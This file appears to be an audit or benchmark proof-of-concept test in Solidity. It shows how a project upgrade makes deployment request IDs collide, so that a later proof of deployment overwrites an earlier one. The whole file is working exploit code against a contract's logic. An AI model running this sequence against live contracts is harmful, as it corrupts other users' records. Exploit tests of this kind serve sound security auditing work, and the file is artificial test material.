// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L14_r1 is ExhibitHarness {
    address constant USER = address(0xB0B);
    address constant WORKER = address(0xA77AC);
    string constant PROPOSAL = "proposal";
    string constant URL = "url";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        vm.prank(USER);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(projectId, PROPOSAL, URL);

        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(projectId, req1);

        vm.prank(WORKER);
        blueprint.submitProofOfDeployment(projectId, req1, "proof1");
        assertEq(blueprint.getDeploymentProof(req1), "proof1");

        vm.prank(USER);
        blueprint.upgradeProject(projectId);

        vm.prank(USER);
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequest(projectId, PROPOSAL, URL);
        assertEq(req2, req1, "request IDs did not collide");

        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(projectId, req2);

        vm.prank(WORKER);
        blueprint.submitProofOfDeployment(projectId, req2, "proof2");

        assertEq(blueprint.getDeploymentProof(req1), "proof2", "proof was not overwritten");
    }
}
